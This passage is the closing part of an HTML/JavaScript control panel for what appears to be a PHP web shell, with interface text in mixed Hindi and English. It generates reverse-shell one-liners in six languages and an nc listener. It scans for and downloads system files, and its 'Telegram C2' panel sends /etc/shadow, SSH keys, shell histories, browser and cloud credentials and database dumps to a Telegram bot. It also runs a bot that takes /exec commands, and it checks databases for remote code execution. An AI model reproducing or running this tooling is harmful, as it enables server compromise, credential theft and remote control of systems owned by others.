                ['php',      'php -r \'$sock=fsockopen("' + ip + '",' + port + ');exec("/bin/sh -i <&3 >&3 2>&3");\''],
                ['python',   'python3 -c \'import socket,subprocess,os;s=socket.socket();s.connect(("' + ip + '",' + port + '));os.dup2(s.fileno(),0);os.dup2(s.fileno(),1);os.dup2(s.fileno(),2);subprocess.call(["/bin/sh","-i"])\''],
                ['nc',       'rm /tmp/f;mkfifo /tmp/f;cat /tmp/f|/bin/sh -i 2>&1|nc ' + ip + ' ' + port + ' >/tmp/f'],
                ['perl',     'perl -e \'use Socket;$i="' + ip + '";$p=' + port + ';socket(S,PF_INET,SOCK_STREAM,getprotobyname("tcp"));if(connect(S,sockaddr_in($p,inet_aton($i)))){open(STDIN,">&S");open(STDOUT,">&S");open(STDERR,">&S");exec("/bin/sh -i");};\''],
                ['ruby',     'ruby -rsocket -e\'f=TCPSocket.open("' + ip + '",' + port + ').to_i;exec sprintf("/bin/sh -i <&%d >&%d 2>&%d",f,f,f)\''],
                ['powershell', 'powershell -nop -c "$c=New-Object System.Net.Sockets.TCPClient(\'' + ip + '\',' + port + ');$s=$c.GetStream();[byte[]]$b=0..65535|%{0};while(($i=$s.Read($b,0,$b.Length))-ne 0){$d=(New-Object -TypeName System.Text.ASCIIEncoding).GetString($b,0,$i);$r=(iex $d 2>&1|Out-String);$r2=$r+\'PS \'+(pwd).Path+\'> \';$e=[text.Encoding]::ASCII.GetBytes($r2);$s.Write($e,0,$e.Length);$s.Flush()}"']
            ];
            let html = '<div class="arm-rs-row"><span class="arm-rs-name">LISTENER</span><span class="arm-rs-code">nc -lvnp ' + armEsc(port) + '</span><button type="button" class="arm-rs-copy" onclick="armCopy(this)">COPY</button><textarea style="display:none;">nc -lvnp ' + armEsc(port) + '</textarea></div>';
            payloads.forEach(function (pl) {
                html += '<div class="arm-rs-row"><span class="arm-rs-name">' + pl[0].toUpperCase() + '</span><span class="arm-rs-code">' + armEsc(pl[1]) + '</span><button type="button" class="arm-rs-copy" onclick="armCopy(this)">COPY</button><textarea style="display:none;">' + armEsc(pl[1]) + '</textarea></div>';
            });
            document.getElementById('armOutput').innerHTML = html;
        }
        function armCopy(btn) {
            const txt = btn.parentElement.querySelector('textarea').value;
            if (navigator.clipboard && navigator.clipboard.writeText) {
                navigator.clipboard.writeText(txt).then(function () {
                    btn.textContent = 'COPIED';
                    setTimeout(function () { btn.textContent = 'COPY'; }, 1500);
                });
            } else {
                const ta = btn.parentElement.querySelector('textarea');
                ta.style.display = 'block'; ta.select();
                document.execCommand('copy'); ta.style.display = 'none';
                btn.textContent = 'COPIED';
                setTimeout(function () { btn.textContent = 'COPY'; }, 1500);
            }
        }
        // ---- ARMORY v2: sysloot / dbdump / mysqludf / file download rendering ----
        let armLastFiles = [];
        function armRunSysloot() {
            const out = document.getElementById('armOutput');
            out.textContent = '[] scanning system for important files ...';
            fetch('?ajax=armory', {
                method: 'POST',
                headers: { 'Content-Type': 'application/json' },
                body: JSON.stringify({ tool: 'sysloot', params: { action: 'list' }, confirm: false })
            }).then(function (r) { return r.json(); }).then(function (d) {
                if (!d.ok) { out.textContent = 'X ERROR: ' + d.error; return; }
                if (d.files && d.files.length) { armRenderFiles(d.files, true, d.data); }
                else { out.textContent = d.data || 'no files found'; }
            }).catch(function (e) { out.textContent = 'X request failed: ' + e; });
        }
        function armRenderFiles(files, withView, text) {
            armLastFiles = files || [];
            const out = document.getElementById('armOutput');
            let html = text
                ? '<div style="white-space:pre-wrap;">' + armEsc(text) + '</div>'
                      + '<div class="arm-loot-head"><i class="fas fa-download"></i> LOOT FILES — CLICK TO DOWNLOAD:</div>'
                : '<div class="arm-loot-head"><i class="fas fa-folder-open"></i> SYSTEM FILES FOUND:</div>';
            armLastFiles.forEach(function (f, i) {
                const sz = f.size > 0 ? (f.size / 1024).toFixed(1) + ' KB' : (f.size === 0 ? '(empty)' : '');
                const locked = (f.ok === false);
                html += '<div class="arm-rs-row">'
                    + '<span class="arm-loot-path' + (locked ? ' arm-loot-path-locked' : '') + '">' + armEsc(f.path)
                    + (locked ? ' <i class="fas fa-lock" title="needs ROOT MODE"></i>' : '')
                    + (sz ? ' <span class="arm-loot-size">' + sz + '</span>' : '') + '</span>'
                    + (withView ? '<button type="button" class="arm-rs-copy" onclick="armSysView(' + i + ')"><i class="fas fa-eye"></i> VIEW</button>' : '')
                    + '<button type="button" class="arm-rs-copy" onclick="armDl(' + i + ')"><i class="fas fa-download"></i> DOWNLOAD</button>'
                    + '</div>';
            });
            if (withView) html += '<div style="color:#666;font-size:.6rem;margin-top:6px;">orange + lock = needs ROOT MODE &middot; VIEW shows contents on screen &middot; DOWNLOAD saves the file</div>';
            out.innerHTML = html;
        }
        function armDl(i) {
            if (!armLastFiles[i]) return;
            window.open('?download_file=' + encodeURIComponent(armLastFiles[i].path), '_blank');
        }
        function armSysView(i) {
            const f = armLastFiles[i];
            if (!f) return;
            const out = document.getElementById('armOutput');
            out.textContent = '[] reading ' + f.path + ' ...';
            fetch('?ajax=armory', {
                method: 'POST',
                headers: { 'Content-Type': 'application/json' },
                body: JSON.stringify({ tool: 'sysloot', params: { action: 'view', path: f.path }, confirm: false })
            }).then(function (r) { return r.json(); }).then(function (d) {
                if (!d.ok) {
                    out.textContent = 'X ERROR: ' + d.error + '\n\n>> enable ROOT MODE (header toggle) to read root-owned files, then retry.';
                    return;
                }
                armLastFiles = d.files || [f];
                out.innerHTML = '<button type="button" class="arm-rs-copy" onclick="armDl(0)" style="margin-bottom:8px;"><i class="fas fa-download"></i> DOWNLOAD THIS FILE</button>'
                    + '<div style="white-space:pre-wrap;">' + armEsc(d.data) + '</div>';
            }).catch(function (e) { out.textContent = 'X request failed: ' + e; });
        }
        // ---- ARMORY v3: Telegram C2 panel ----
        const TG_ITEMS = [
            ['sysinfo', 'System info (host, IP, sessions, ports)'],
            ['passwd', '/etc/passwd'],
            ['shadow', '/etc/shadow (root mode)'],
            ['sudoers', '/etc/sudoers (root mode)'],
            ['sshkeys', 'SSH keys (files)'],
            ['histories', 'Shell histories (all users)'],
            ['browser', 'Browser cred stores (files)'],
            ['cloud', 'Cloud creds (AWS/GCP/k8s)'],
            ['credharvest', 'Config cred scan'],
            ['netmap', 'Network map'],
            ['cron', 'Cron + timers'],
            ['logs', 'Auth logs (root mode)'],
            ['dbdump', 'DB dump (creds below)']
        ];
        function armOpenTg() {
            document.getElementById('armToolFormTitle').innerHTML = '<i class="fas fa-paper-plane" style="color:#229ED9"></i> TELEGRAM C2';
            document.getElementById('armToolDesc').textContent = 'Bot token do — sara data Telegram pe bhejo (ek-ek karke), files bhejo, SQL database browse karo + RCE check, aur background bot jo /exec commands leta hai.';
            let checks = '';
            TG_ITEMS.forEach(function (it) {
                checks += '<label><input type="checkbox" value="' + it[0] + '" checked> ' + it[1] + '</label>';
            });
            document.getElementById('armToolForm').innerHTML =
                '<label class="arm-field arm-field-full"><span>Bot Token (@BotFather se milta hai)</span><input type="password" id="tgToken" placeholder="123456789:AAF3xxxxxxxx..."></label>' +
                '<label class="arm-field"><span>Chat ID (blank = auto-detect)</span><input type="text" id="tgChat" placeholder="auto"></label>' +
                '<div class="tg-btnrow">' +
                '<button type="button" class="tg-btn" onclick="armTgAction(\'setup\')"><i class="fas fa-plug"></i> SETUP</button>' +
                '<button type="button" class="tg-btn" onclick="armTgAction(\'status\')"><i class="fas fa-info-circle"></i> STATUS</button>' +
                '<button type="button" class="tg-btn" onclick="armTgAction(\'start_bot\')"><i class="fas fa-play"></i> START BOT</button>' +
                '<button type="button" class="tg-btn" onclick="armTgAction(\'stop_bot\')"><i class="fas fa-stop"></i> STOP BOT</button>' +
                '<button type="button" class="tg-btn tg-btn-danger" onclick="armTgConfirmRemove()"><i class="fas fa-trash"></i> REMOVE TOKEN</button>' +
                '</div>' +
                '<div class="tg-sec">SELECT DATA TO EXFIL (ek-ek karke Telegram pe jayega):</div>' +
                '<div id="tgItems">' + checks + '</div>' +
                '<button type="button" class="arm-run-btn" style="grid-column:1/-1;margin-top:8px;background:linear-gradient(90deg,#229ED9,#1b7fa3);" onclick="armTgSendSelected()"><i class="fas fa-paper-plane"></i> SEND SELECTED TO TELEGRAM</button>' +
                '<div class="tg-sec" style="margin-top:10px;"><i class="fas fa-database"></i> SQL BROWSER — auto-connect, data dekho, RCE check:</div>' +
                '<div class="tg-dbcfg">' +
                '<input type="text" id="tgDbHost" placeholder="db host (:port)">' +
                '<input type="text" id="tgDbUser" placeholder="db user">' +
                '<input type="password" id="tgDbPass" placeholder="db pass">' +
                '<input type="text" id="tgDbName" placeholder="db name">' +
                '</div>' +
                '<div class="tg-btnrow">' +
                '<button type="button" class="tg-btn" onclick="armTgDb(\'dbscan\')"><i class="fas fa-magic"></i> AUTO-CONNECT &amp; ENUM</button>' +
                '<button type="button" class="tg-btn" onclick="armTgDb(\'dbtables\')"><i class="fas fa-folder-open"></i> BROWSE DB</button>' +
                '<button type="button" class="tg-btn" onclick="armTgDb(\'dbrce\')"><i class="fas fa-skull"></i> RCE CHECK</button>' +
                '<button type="button" class="tg-btn" onclick="armTgDbDump(\'full\')"><i class="fas fa-download"></i> DB DUMP DOWNLOAD</button>' +
                '<button type="button" class="tg-btn" onclick="armTgDbDump(\'selected\')"><i class="fas fa-check-square"></i> SELECTED TABLES DUMP</button>' +
                '</div>' +
                '<div id="tgSqlChips"></div>' +
                '<div class="tg-sec" style="margin-top:10px;"><i class="fas fa-box-open"></i> LOOT FILES — sab kaam ki files (root ki bhi):</div>' +
                '<div class="tg-btnrow">' +
                '<button type="button" class="tg-btn" onclick="armTgLootScan()"><i class="fas fa-search"></i> SCAN FILES</button>' +
                '<button type="button" class="tg-btn" onclick="armTgLootSend()"><i class="fas fa-upload"></i> SEND SELECTED FILES</button>' +
                '</div>' +
                '<div id="tgLoot"></div>';
            document.getElementById('armRunBtn').style.display = 'none';
            document.getElementById('armConfirmBox').style.display = 'none';
            document.getElementById('armOutput').textContent = '// 1) token paste karo -> SETUP  2) items select -> SEND  3) AUTO-CONNECT -> SQL browse + RCE  4) SCAN FILES -> loot bhejo  5) START BOT for /exec commands';
            document.getElementById('armToolsWrap').style.display = 'none';
            document.getElementById('armToolDetail').style.display = 'block';
        }

        function armTgAction(action) {
            const out = document.getElementById('armOutput');
            out.textContent = '[] ' + action + ' ...';
            const params = { action: action };
            if (action === 'setup') {
                params.token = document.getElementById('tgToken').value.trim();
                params.chat_id = document.getElementById('tgChat').value.trim();
                if (!params.token) { out.textContent = 'X paste bot token first (from @BotFather)'; return; }
            }
            fetch('?ajax=armory', {
                method: 'POST', headers: { 'Content-Type': 'application/json' },
                body: JSON.stringify({ tool: 'tgc2', params: params, confirm: false })
            }).then(function (r) { return r.json(); }).then(function (d) {
                out.textContent = d.ok ? d.data : 'X ERROR: ' + d.error;
            }).catch(function (e) { out.textContent = 'X request failed: ' + e; });
        }
        function armTgConfirmRemove() {
            if (confirm('Telegram token REMOVE karna hai?\n\nBackground bot bhi band ho jayega.\nData exfil ruk jayega.')) armTgAction('remove');
        }
        function armTgSendSelected() {
            const out = document.getElementById('armOutput');
            const boxes = document.querySelectorAll('#tgItems input:checked');
            const items = Array.prototype.map.call(boxes, function (b) { return b.value; });
            if (!items.length) { out.textContent = 'X select at least one item'; return; }
            const dbc = {
                host: document.getElementById('tgDbHost').value.trim(),
                user: document.getElementById('tgDbUser').value.trim(),
                pass: document.getElementById('tgDbPass').value,
                db: document.getElementById('tgDbName').value.trim()
            };
            let i = 0;
            out.textContent = '[] sending ' + items.length + ' item(s) to telegram, one by one ...\n';
            (function next() {
                if (i >= items.length) {
                    out.textContent += '\n========================================\n[\u2713] ALL DONE \u2014 ' + items.length + ' item(s) processed. Check Telegram.';
                    out.scrollTop = out.scrollHeight;
                    return;
                }
                const item = items[i];
                i++;
                out.textContent += '\n[' + i + '/' + items.length + '] ' + item + ' ...';
                out.scrollTop = out.scrollHeight;
                fetch('?ajax=armory', {
                    method: 'POST', headers: { 'Content-Type': 'application/json' },
                    body: JSON.stringify({ tool: 'tgc2', params: Object.assign({ action: 'send', item: item }, dbc), confirm: false })
                }).then(function (r) { return r.json(); }).then(function (d) {
                    out.textContent += d.ok ? '\n' + d.data : '\nX FAIL: ' + d.error;
                    out.scrollTop = out.scrollHeight;
                    next();
                }).catch(function (e) {
                    out.textContent += '\nX request failed: ' + e;
                    next();
                });
            })();
        }
        // ---- ARMORY v4: TG SQL browser + RCE + loot files ----
        function armTgDb(action, extra) {
            const out = document.getElementById('armOutput');
            const p = Object.assign({
                action: action,
                host: document.getElementById('tgDbHost').value.trim(),
                user: document.getElementById('tgDbUser').value.trim(),
                pass: document.getElementById('tgDbPass').value,
                db: document.getElementById('tgDbName').value.trim()
            }, extra || {});
            if ((action === 'dbtables' || action === 'dbrows') && !p.db) { out.textContent = 'X DB name fill karo — AUTO-CONNECT chalao to db chips aa jayenge, click karo'; return; }
            if (action !== 'dbscan' && (!p.host || !p.user)) { out.textContent = 'X host/user fill karo — ya pehle AUTO-CONNECT chalao (creds auto-fill ho jayenge)'; return; }
            out.textContent = '[] ' + action + ' ...';
            fetch('?ajax=armory', {
                method: 'POST', headers: { 'Content-Type': 'application/json' },
                body: JSON.stringify({ tool: 'tgc2', params: p, confirm: false })
            }).then(function (r) { return r.json(); }).then(function (d) {
                out.textContent = d.ok ? d.data : 'X ERROR: ' + d.error;
                if (d.ok && d.files && d.files.length) armRenderFiles(d.files, false, d.data);
                if (d.creds) {
                    document.getElementById('tgDbHost').value = d.creds.host;
                    document.getElementById('tgDbUser').value = d.creds.user;
                    document.getElementById('tgDbPass').value = d.creds.pass;
                }
                const chips = document.getElementById('tgSqlChips');
                if (d.dbs && d.dbs.length) {
                    let h = '<div class="tg-chiplbl">DATABASES (click = browse):</div>';
                    d.dbs.forEach(function (db) { h += '<button type="button" class="tg-chip" onclick="armTgDbPick(\'' + db.replace(/'/g, "\\'") + '\')">' + db + '</button>'; });
                    chips.innerHTML = h;
                } else if (d.tables && d.tables.length) {
                    let h = '<div class="tg-chiplbl">TABLES (click = data dekho · checkbox = dump select):</div>';
                    d.tables.forEach(function (tb) { h += '<span class="tg-chip tg-chip-t" onclick="armTgDbRows(\'' + tb.replace(/'/g, "\\'") + '\')"><input type="checkbox" class="tg-tbl-chk" value="' + tb.replace(/"/g, '&quot;') + '" onclick="event.stopPropagation()" title="dump me select karo"> ' + tb + '</span>'; });
                    chips.innerHTML = h;
                } else if (action === 'dbscan' || action === 'dbtables') {
                    chips.innerHTML = '';
                }
            }).catch(function (e) { out.textContent = 'X request failed: ' + e; });
        }
        function armTgDbPick(db) {
            document.getElementById('tgDbName').value = db;
            armTgDb('dbtables');
        }
        function armTgDbRows(table) {
            armTgDb('dbrows', { table: table });
        }
        function armTgDbDump(mode) {
            const out = document.getElementById('armOutput');
            const p = {
                action: 'dbdumpdl',
                host: document.getElementById('tgDbHost').value.trim(),
                user: document.getElementById('tgDbUser').value.trim(),
                pass: document.getElementById('tgDbPass').value,
                db: document.getElementById('tgDbName').value.trim()
            };
            if (!p.host || !p.user) { out.textContent = 'X host/user fill karo — ya pehle AUTO-CONNECT chalao (creds auto-fill honge)'; return; }
            if (mode === 'selected') {
                const chks = document.querySelectorAll('.tg-tbl-chk:checked');
                if (!chks.length) { out.textContent = 'X pehle BROWSE DB chalao — table chips ke checkbox tick karo\n(chip click = data dekhna, checkbox tick = dump me select)'; return; }
                if (!p.db) { out.textContent = 'X DB name field khali hai — db chip click karke ya manually daalo'; return; }
                p.tables = Array.prototype.map.call(chks, function (c) { return c.value; }).join(',');
            }
            out.textContent = '[] generating dump (' + (mode === 'selected' ? 'selected tables' : (p.db ? 'db: ' + p.db : 'ALL databases')) + ') ...';
            fetch('?ajax=armory', {
                method: 'POST', headers: { 'Content-Type': 'application/json' },
                body: JSON.stringify({ tool: 'tgc2', params: p, confirm: false })
            }).then(function (r) { return r.json(); }).then(function (d) {
                out.textContent = d.ok ? d.data : 'X ERROR: ' + d.error;
                if (d.ok && d.files && d.files.length) armRenderFiles(d.files, false, d.data);
            }).catch(function (e) { out.textContent = 'X request failed: ' + e; });
        }
        function armTgLootScan() {
            const out = document.getElementById('armOutput');
            out.textContent = '[] scanning filesystem for valuable files ... (thoda time lagega)';
            fetch('?ajax=armory', {
                method: 'POST', headers: { 'Content-Type': 'application/json' },
                body: JSON.stringify({ tool: 'tgc2', params: { action: 'lootscan' }, confirm: false })
            }).then(function (r) { return r.json(); }).then(function (d) {
                out.textContent = d.ok ? d.data : 'X ERROR: ' + d.error;
                const box = document.getElementById('tgLoot');
                if (!d.files || !d.files.length) { box.innerHTML = '<div class="tg-empty">koi file nahi mili</div>'; return; }
                let h = '';
                d.files.forEach(function (f) {
                    const dis = f.ok || f.root ? '' : ' disabled';
                    h += '<label class="tg-loot' + (f.ok ? '' : ' tg-loot-lock') + dis + '">' +
                        '<input type="checkbox" value="' + f.path.replace(/"/g, '&quot;') + '"' + dis + (f.ok ? ' checked' : '') + '> ' +
                        '<span class="tg-loot-p">' + f.path + '</span>' +
                        '<span class="tg-loot-s">' + f.size + '</span>' +
                        (f.root && !f.ok ? ' <i class="fas fa-lock" title="root-locked"></i>' : '') +
                        '</label>';
                });
                box.innerHTML = h;
            }).catch(function (e) { out.textContent = 'X request failed: ' + e; });
        }
        function armTgLootSend() {
            const out = document.getElementById('armOutput');
            const boxes = document.querySelectorAll('#tgLoot input:checked');
            const paths = Array.prototype.map.call(boxes, function (b) { return b.value; });
            if (!paths.length) { out.textContent = 'X pehle SCAN FILES chalao aur files select karo'; return; }
            let i = 0;
            out.textContent = '[] sending ' + paths.length + ' file(s) to telegram ...\n';
            (function next() {
                if (i >= paths.length) {
                    out.textContent += '\n========================================\n[\u2713] ALL FILES DONE \u2014 ' + paths.length + ' sent. Check Telegram.';
                    out.scrollTop = out.scrollHeight;
                    return;
                }
                const p = paths[i];
                i++;
                out.textContent += '\n[' + i + '/' + paths.length + '] ' + p;
                out.scrollTop = out.scrollHeight;
                fetch('?ajax=armory', {
                    method: 'POST', headers: { 'Content-Type': 'application/json' },
                    body: JSON.stringify({ tool: 'tgc2', params: { action: 'sendfile', path: p }, confirm: false })
                }).then(function (r) { return r.json(); }).then(function (d) {
                    out.textContent += d.ok ? ' \u2713' : ' \u2014 FAIL: ' + d.error;
                    out.scrollTop = out.scrollHeight;
                    next();
                }).catch(function (e) {
                    out.textContent += ' \u2014 request failed: ' + e;
                    next();
                });
            })();
        }
    </script>
</body>
</html>
